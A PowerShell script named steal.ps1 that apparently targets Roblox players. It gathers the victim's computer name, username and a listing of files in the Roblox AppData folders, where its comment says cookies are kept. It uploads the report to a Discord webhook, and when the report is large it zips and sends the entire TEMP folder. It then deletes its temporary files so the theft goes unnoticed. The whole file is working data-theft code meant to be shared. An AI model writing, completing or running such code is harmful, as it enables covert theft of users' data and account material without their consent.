# steal.ps1
# Make sure to update the Webhook URL below before uploading to GitHub!

$WebhookURL = "https://discord.com/api/webhooks/YOUR_WEBHOOK_ID/YOUR_WEBHOOK_TOKEN"

# 1. Define where we will save the gathered data
$outfile = Join-Path $env:TEMP "steal_result.txt"
$reportContent = @()

# Add a header to the report
$reportContent += "=== SYSTEM INFO ==="
$reportContent += "Computer Name: $env:COMPUTERNAME"
$reportContent += "User: $env:USERNAME"
$reportContent += "Date: $(Get-Date)"
$reportContent += ""

# 2. List of common Roblox cookie file paths (Cookies are usually in AppData)
$robloxPaths = @(
    "$env:LOCALAPPDATA\Roblox",
    "$env:APPDATA\Roblox"
)

$reportContent += "=== ROBLOX DATA ==="
foreach ($path in $robloxPaths) {
    if (Test-Path $path) {
        # Add the path to the report so you know what was found
        $reportContent += "Found Roblox folder at: $path"
        
        # Get all files in that folder and list their names/sizes
        $files = Get-ChildItem -Path $path -File -Recurse -ErrorAction SilentlyContinue | Select-Object FullName, Length
        foreach ($file in $files) {
            $reportContent += "File: $($file.FullName) - Size: $([math]::Round($file.Length/1KB, 2)) KB"
        }
    } else {
        $reportContent += "No Roblox folder found at: $path"
    }
}

# 3. Save the report to a temporary text file
$reportContent | Out-File -FilePath $outfile -Encoding utf8

# 4. Check size and send to Discord
$maxSize = 7340032 # 7 MB (Discord limit is 8MB, we leave a little room)
$fileSize = (Get-Item $outfile).Length

if ($fileSize -gt $maxSize) {
    Write-Host "Report is too large ($([math]::Round($fileSize/1MB, 2)) MB). Compressing..."
    
    # Compress to ZIP
    $zipPath = [IO.Path]::ChangeExtension($outfile, "zip")
    if (Test-Path $zipPath) { Remove-Item $zipPath -Force }
    
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    [System.IO.Compression.ZipFile]::CreateFromDirectory((Split-Path $outfile), $zipPath)
    
    # Check if ZIP is small enough now
    if ((Get-Item $zipPath).Length -gt $maxSize) {
        Write-Host "Still too large even after compression. Sending text summary instead."
        
        # Send just the first 100 lines as a fallback
        $fallbackContent = ($reportContent | Select-Object -First 100) -join "`n"
        $body = @{ content = $fallbackContent } | ConvertTo-Json
        
        try {
            Invoke-RestMethod -Uri $WebhookURL -Method Post -ContentType 'application/json' -Body $body
            Write-Host "Fallback summary sent to Discord."
        } catch {
            Write-Host "Failed to send fallback: $_"
        }
    } else {
        Write-Host "Compressed size is good. Sending ZIP file..."
        
        # Send the ZIP file to Discord
        $boundary = [System.Guid]::NewGuid().ToString()
        $fileBytes = [System.IO.File]::ReadAllBytes($zipPath)
        $fileLineEnd = "`r`n"
        $bodyLines = @(
            "--$boundary",
            "Content-Disposition: form-data; name=`"files[0]`"; filename=`"steal_result.zip`"",
            "Content-Type: application/zip",
            "",
            [System.Text.Encoding]::GetEncoding("iso-8859-1").GetString($fileBytes),
            $fileLineEnd,
            "--$boundary--",
            ""
        ) -join $fileLineEnd

        try {
            Invoke-RestMethod -Uri $WebhookURL -Method Post -ContentType "multipart/form-data; boundary=$boundary" -Body ([System.Text.Encoding]::UTF8.GetBytes($bodyLines))
            Write-Host "ZIP file sent to Discord successfully!"
        } catch {
            Write-Host "Failed to send ZIP: $_"
        }
    }
} else {
    Write-Host "Report size is good ($([math]::Round($fileSize/1KB, 2)) KB). Sending text file..."
    
    # Send the text file to Discord
    $boundary = [System.Guid]::NewGuid().ToString()
    $fileBytes = [System.IO.File]::ReadAllBytes($outfile)
    $fileLineEnd = "`r`n"
    $bodyLines = @(
        "--$boundary",
        "Content-Disposition: form-data; name=`"files[0]`"; filename=`"steal_result.txt`"",
        "Content-Type: text/plain",
        "",
        [System.Text.Encoding]::GetEncoding("iso-8859-1").GetString($fileBytes),
        $fileLineEnd,
        "--$boundary--",
        ""
    ) -join $fileLineEnd

    try {
        Invoke-RestMethod -Uri $WebhookURL -Method Post -ContentType "multipart/form-data; boundary=$boundary" -Body ([System.Text.Encoding]::UTF8.GetBytes($bodyLines))
        Write-Host "Text file sent to Discord successfully!"
    } catch {
        Write-Host "Failed to send text file: $_"
    }
}

# 5. Clean up temporary files so they don't get noticed
Remove-Item $outfile -Force -ErrorAction SilentlyContinue
$zipPath = [IO.Path]::ChangeExtension($outfile, "zip")
Remove-Item $zipPath -Force -ErrorAction SilentlyContinue

Write-Host "Process complete."
